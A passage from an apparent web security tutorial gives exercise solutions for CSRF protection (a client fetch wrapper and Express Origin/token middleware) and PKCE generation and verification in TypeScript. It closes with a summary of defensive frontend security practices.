Client: a `apiFetch` that sends cookies and a CSRF header for unsafe methods. Server: Express
middleware that rejects unsafe requests whose `Origin` is not allowed or whose token does not
match the cookie.

**Solution**

```ts
// client
export async function apiFetch(path: string, init: RequestInit = {}) {
  const method = (init.method ?? 'GET').toUpperCase();
  const headers = new Headers(init.headers);
  if (!['GET', 'HEAD', 'OPTIONS'].includes(method)) {
    const m = document.cookie.match(/(?:^|; )csrf=([^;]+)/);
    if (m) headers.set('X-CSRF-Token', decodeURIComponent(m[1]));
  }
  const res = await fetch(path, { ...init, method, headers, credentials: 'include' });
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  return res;
}
```

```ts
// server (Express, with cookie-parser)
import crypto from 'node:crypto';

const ALLOWED_ORIGINS = new Set(['https://app.example.com']);
const SAFE = new Set(['GET', 'HEAD', 'OPTIONS']);

export function csrfGuard(req, res, next) {
  if (SAFE.has(req.method)) return next();
  const origin = req.get('origin');
  if (!origin || !ALLOWED_ORIGINS.has(origin)) return res.sendStatus(403);
  const cookie = req.cookies.csrf ?? '';
  const header = req.get('x-csrf-token') ?? '';
  const ok = cookie.length > 0 && cookie.length === header.length &&
    crypto.timingSafeEqual(Buffer.from(cookie), Buffer.from(header));
  return ok ? next() : res.sendStatus(403);
}
```

Why it works: a cross-site attacker cannot read the `csrf` cookie, so it cannot copy it into
the header, and its `Origin` header will not be on the list. `timingSafeEqual` avoids timing
leaks. For production, bind the token to the session (signed double-submit).
:::

:::exercise Generate a PKCE pair and verify it
Write `createPkce()` returning `{ verifier, challenge }` and a `verify(verifier, challenge)`
function that does what the identity provider does.

**Solution**

```ts
const enc = new TextEncoder();

function b64url(buf: ArrayBuffer | Uint8Array): string {
  const bytes = buf instanceof Uint8Array ? buf : new Uint8Array(buf);
  let s = '';
  for (const b of bytes) s += String.fromCharCode(b);
  return btoa(s).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}

export async function createPkce() {
  const verifier = b64url(crypto.getRandomValues(new Uint8Array(32))); // 43 chars
  const challenge = b64url(await crypto.subtle.digest('SHA-256', enc.encode(verifier)));
  return { verifier, challenge };
}

export async function verify(verifier: string, challenge: string) {
  const hash = b64url(await crypto.subtle.digest('SHA-256', enc.encode(verifier)));
  return hash === challenge;
}

const { verifier, challenge } = await createPkce();
console.log(await verify(verifier, challenge));       // → true
console.log(await verify(verifier + 'x', challenge)); // → false
```

Why it works: SHA-256 is one-way, so the challenge sent in the browser redirect reveals
nothing about the verifier. Only the client that created the verifier can redeem the code.
A 32-byte random value gives a 43-character verifier, inside the 43–128 range RFC 7636 needs.
:::

:::remember
- The browser is never a security boundary: enforce every permission on the server.
- React escapes text, but `dangerouslySetInnerHTML`, URLs, DOM writes and embedded JSON are holes.
- A strict, nonce-based CSP with `'strict-dynamic'` is the second line of defence against XSS.
- CSRF: explicit `SameSite` cookies, CSRF tokens, Origin checks, and never change state on GET.
- CORS protects users from cross-origin reads; it does not protect your server.
- Block framing with `frame-ancestors` (plus `X-Frame-Options` for old browsers).
- No storage survives XSS; httpOnly cookies or a BFF stop token theft. Prefer a BFF for sensitive apps.
- SPAs use authorization code + PKCE; the implicit flow is deprecated.
- Lockfiles, audits, update bots, blocked install scripts and SRI protect your supply chain.
- Anything in the bundle is public: secrets live only on the server.
:::
